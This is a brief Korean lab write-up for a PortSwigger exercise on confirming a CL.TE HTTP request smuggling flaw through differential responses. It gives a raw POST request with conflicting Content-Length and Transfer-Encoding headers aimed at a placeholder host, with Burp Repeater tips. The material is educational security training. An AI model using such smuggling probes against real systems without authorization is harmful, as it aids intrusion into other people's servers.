# HTTP 요청 스머글링: 응답 차이로 CL.TE 취약점 확인하기

- 원문: [Lab](https://portswigger.net/web-security/request-smuggling/finding/lab-confirming-cl-te-via-differential-responses)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

차등 응답으로 CL.TE 취약점을 확인한다.

## 풀이

프론트는 CL, 백엔드는 TE로 해석하게 만들어 뒤따르는 요청이 비정상 처리되는지 본다.

```
POST / HTTP/1.1
Host: VICTIM
Content-Length: 4
Transfer-Encoding: chunked

1
A
```

두 번째 요청에서 오류/지연이 생기면 CL.TE.

## 포인트

- Repeater에서 Content-Length 자동 갱신 끄기, HTTP/1로 전송.
